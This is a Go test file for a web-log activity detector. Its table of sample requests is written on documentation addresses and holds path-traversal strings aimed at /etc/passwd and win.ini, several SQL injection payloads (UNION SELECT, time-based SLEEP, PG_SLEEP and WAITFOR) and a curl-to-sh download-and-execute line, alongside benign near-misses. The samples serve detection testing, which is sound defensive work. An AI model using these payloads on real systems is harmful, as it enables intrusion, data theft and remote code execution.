package activity

import (
	"fmt"
	"slices"
	"strings"
	"testing"
)

// union is the request of an injected query that requestCases holds.
const union = `2026-09-08T03:41:00Z 203.0.113.77 GET 500 /search?q=1' UNION ALL SELECT NULL,NULL-- -`

// requestCases are requests of a log, each written as weblog.Request.String
// writes it, on documentation addresses. They also feed the corpus.
//
//nolint:gochecknoglobals // a table shared by two tests
var requestCases = []struct {
	line string
	want []string
}{
	{`2026-09-08T03:21:10Z 203.0.113.77 PUT 200 /datastore/image?image=../../../opt/app/lib/python3.11/site-packages/sitecustomize`, []string{"PathTraversalRequest"}},
	{`2026-09-08T03:21:11Z 203.0.113.77 GET 200 /download?f=..\..\windows\win.ini`, []string{"PathTraversalRequest"}},
	{`2026-09-08T03:21:12Z 203.0.113.77 GET 404 /static/..%2F..%2Fetc/hosts`, []string{"PathTraversalRequest"}},
	{`2026-09-08T03:21:13Z 203.0.113.77 GET 404 /static/%2e%2e/%2e%2e/etc/hosts`, []string{"PathTraversalRequest"}},
	{`2026-09-08T03:21:14Z 203.0.113.77 GET 400 ../../etc/hosts`, []string{"PathTraversalRequest"}},
	{`2026-09-08T03:21:15Z 203.0.113.77 GET 200 /view?f=a b ../../etc/hosts`, []string{"PathTraversalRequest"}},
	{`2026-09-08T03:21:16Z 198.51.100.20 GET 200 /files/report..pdf`, nil},
	{`2026-09-08T03:21:17Z 198.51.100.20 GET 200 /files/v1..2/notes.txt`, nil},
	{`2026-09-08T03:21:18Z 198.51.100.23 GET 200 /wiki/Relative_path?see=../`, nil},
	{`2026-09-08T03:21:19Z 198.51.100.23 GET 200 /docs/a/../b/index.html`, nil},
	{`2026-09-08T03:21:20Z 203.0.113.77 GET 200 /download?f=..%2F../etc/hosts`, []string{"PathTraversalRequest"}},
	{`- 203.0.113.77 GET 200 /dl?f=../../etc/passwd`, []string{"PathTraversalRequest"}},
	{`cat ../../etc/hosts`, nil},

	{union, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:01Z 203.0.113.77 GET 200 /item?id=1 AND 5361=5361`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:02Z 203.0.113.77 GET 200 /item?id=1 OR NOT 7488=7488`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:03Z 203.0.113.77 GET 200 /item?id=1' AND SLEEP(5)-- -`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:04Z 203.0.113.77 GET 200 /item?id=1);SELECT PG_SLEEP(5)--`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:05Z 203.0.113.77 GET 200 /item?id=1 AND 7488=BENCHMARK(5000000,MD5(0x41))`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:06Z 203.0.113.77 GET 200 /item?id=1;WAITFOR DELAY '0:0:5'--`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:07Z 203.0.113.77 GET 500 /item?id=1 AND EXTRACTVALUE(5361,CONCAT(0x5c,0x71))`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:08Z 203.0.113.77 GET 200 /item?id=1/**/UNION/**/ALL/**/SELECT/**/NULL`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:09Z 198.51.100.20 GET 200 /search?q=select`, nil},
	{`2026-09-08T03:41:10Z 198.51.100.20 GET 200 /search?q=union station`, nil},
	{`2026-09-08T03:41:11Z 198.51.100.20 GET 200 /search?q=rock and roll`, nil},
	{`2026-09-08T03:41:12Z 198.51.100.20 GET 200 /docs/select-a-plan`, nil},
	{`2026-09-08T04:01:00Z 198.51.100.20 GET 200 /docs/search?q=how to write union select query`, nil},
	{`2026-09-08T04:01:01Z 198.51.100.21 GET 200 /forum/search?q=python wait for sleep(5) in loop`, nil},
	{`2026-09-08T04:01:02Z 198.51.100.22 GET 200 /docs/search?q=where id and 1=1`, nil},
	{`2026-09-08T04:01:03Z 198.51.100.22 GET 200 /docs/search?q=union all select from a table`, nil},
	{`2026-09-08T03:41:13Z 203.0.113.77 GET 200 /item?id=1) AND 5361=5361 AND (3830=3830`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:14Z 203.0.113.77 GET 200 /item?id=1 RLIKE !SLEEP(5)`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:15Z 203.0.113.77 GET 200 /item?id=1 AND 7488=(SELECT 7488 FROM PG_SLEEP(5))`, []string{"SqlInjectionRequest"}},
	{`2026-09-08T03:41:16Z 203.0.113.77 GET 500 /item?id=1 UNION ALL SELECT 7488,CONCAT(0x71,0x72)-- -`, []string{"SqlInjectionRequest"}},
	{`- 203.0.113.5 GET 200 /item?id=1 UNION ALL SELECT 1`, []string{"SqlInjectionRequest"}},
	{`SELECT name FROM users WHERE id = 1 AND 5361=5361`, nil},

	{`2026-09-08T03:10:00Z 203.0.113.77 GET 404 /nice ports,/Trinity.txt.bak`, []string{"ServiceProbe"}},
	{`2026-09-08T03:10:01Z 198.51.100.20 GET 404 /nice-ports/Trinity.txt`, nil},

	{`2026-09-08T03:50:00Z 203.0.113.77 GET 200 /cgi-bin/x?c=curl http://203.0.113.5/x.sh | sh`, []string{"ShellDownloadAndExecute"}},
}

// A request shows an activity by its shape, and only a request does.
func TestDetectRequests(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	for _, tt := range requestCases {
		t.Run(tt.line, func(t *testing.T) {
			if got := names(table.Detect(tt.line)); !slices.Equal(got, tt.want) {
				t.Errorf("Detect(%q) = %q, want %q", tt.line, got, tt.want)
			}
		})
	}
}

// Thirty paths one client misses within ten minutes of the clock are a scan;
// three, one path with thirty queries, thirty clients and a day of misses are
// not. A request with no time is in one window with every other.
func TestDetectWordlistScan(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	request := func(client, target string, status int) string {
		return fmt.Sprintf("2026-09-08T03:12:44Z %s GET %d %s\n", client, status, target)
	}
	var scan, visitor, queries, clients, found, window, day, across, timeless strings.Builder
	for i := range 30 {
		fmt.Fprintf(&window, "2026-09-08T03:1%d:%02dZ 203.0.113.77 GET 404 /w%d\n", i/3, i, i)
		fmt.Fprintf(&day, "2026-09-08T%02d:%d0:00Z 203.0.113.77 GET 404 /w%d\n", i*4/5, i%6, i)
		fmt.Fprintf(&across, "2026-09-08T03:%02d:00Z 203.0.113.77 GET 404 /w%d\n", 5+i/3, i)
		fmt.Fprintf(&timeless, "- 203.0.113.77 GET 404 /w%d\n", i)
		scan.WriteString(request("203.0.113.77", fmt.Sprintf("/w%d", i), 404))
		queries.WriteString(request("203.0.113.77", fmt.Sprintf("/search?q=%d", i), 404))
		clients.WriteString(request(fmt.Sprintf("198.51.100.%d", i+1), "/favicon.ico", 404))
		found.WriteString(request("203.0.113.77", fmt.Sprintf("/w%d", i), 200))
	}
	for i := range 3 {
		visitor.WriteString(request("198.51.100.20", fmt.Sprintf("/old%d.html", i), 404))
	}
	for _, tt := range []struct {
		name, text string
		lines      int
	}{
		{"thirty paths missed", scan.String(), 30},
		{"three paths missed", visitor.String(), 0},
		{"one path, thirty queries", queries.String(), 0},
		{"thirty clients", clients.String(), 0},
		{"thirty paths found", found.String(), 0},
		{"a scan beside a visitor", scan.String() + visitor.String(), 30},
		{"thirty paths within ten minutes", window.String(), 30},
		{"thirty paths over a day", day.String(), 0},
		{"thirty paths across two windows", across.String(), 0},
		{"thirty paths with no time", timeless.String(), 30},
	} {
		lines := 0
		for _, hit := range table.Detect(tt.text) {
			if hit.Name == "WordlistScan" {
				lines = hit.Lines
			}
		}
		if lines != tt.lines {
			t.Errorf("%s: WordlistScan on %d lines, want %d", tt.name, lines, tt.lines)
		}
	}
}

// A request names the client that asked it apart from what it acted on, and
// a traversal what it leads to.
func TestDetectRequestSubjects(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	var scan strings.Builder
	for i := range 30 {
		fmt.Fprintf(&scan, "2026-09-08T03:12:44Z 203.0.113.77 GET 404 /w%d\n", i)
	}
	asked := []Subject{{"asked by", "203.0.113.77"}}
	var timeless strings.Builder
	for i := range 30 {
		fmt.Fprintf(&timeless, "- 203.0.113.77 GET 404 /w%d\n", i)
	}
	tests := []struct {
		activity, text string
		subjects, by   []Subject
	}{
		{"PathTraversalRequest", requestCases[0].line, []Subject{{"file", "opt/app/lib/python3.11/site-packages/sitecustomize"}}, asked},
		{"PathTraversalRequest", requestCases[1].line, []Subject{{"file", `windows\win.ini`}}, asked},
		{"SqlInjectionRequest", union, nil, asked},
		{"ServiceProbe", `2026-09-08T03:10:00Z 2001:db8::7 GET 404 /nice ports,/Trinity.txt.bak`, nil, []Subject{{"asked by", "2001:db8::7"}}},
		{"WordlistScan", scan.String(), nil, asked},
		{"WordlistScan", timeless.String(), nil, asked},
		{"PathTraversalRequest", `- - GET 200 /dl?f=../../etc/hosts`, []Subject{{"file", "etc/hosts"}}, nil},
	}
	for _, tt := range tests {
		t.Run(tt.activity, func(t *testing.T) {
			found := false
			for _, h := range table.Detect(tt.text) {
				if h.Name != tt.activity {
					continue
				}
				found = true
				if e := h.Evidence[0]; !slices.Equal(e.Subjects, tt.subjects) || !slices.Equal(e.By, tt.by) {
					t.Errorf("subjects %q by %q, want %q by %q", e.Subjects, e.By, tt.subjects, tt.by)
				}
			}
			if !found {
				t.Errorf("%s is not found", tt.activity)
			}
		})
	}
}

// DetectLines gives what DetectFile gives, and every line that shows an
// activity, past the lines a hit keeps.
func TestDetectLines(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	var many strings.Builder
	for range 14 {
		many.WriteString(requestCases[0].line + "\n")
	}
	for _, tt := range []struct {
		name, text string
		want       []int
	}{
		{"none", "nothing here\n", nil},
		{"a request among others", "first\n" + requestCases[0].line + "\nthird\n" + union + "\n", []int{2, 4}},
		{"more than a hit keeps", many.String(), []int{1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14}},
		{"a command over lines", "first\nuseradd \\\n  -m svc\n", []int{2}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			hits, lines := table.DetectLines("", tt.text)
			if !slices.Equal(lines, tt.want) {
				t.Errorf("lines = %v, want %v", lines, tt.want)
			}
			if !slices.Equal(names(hits), names(table.DetectFile("", tt.text))) {
				t.Errorf("hits = %q, want those of DetectFile", names(hits))
			}
		})
	}
}
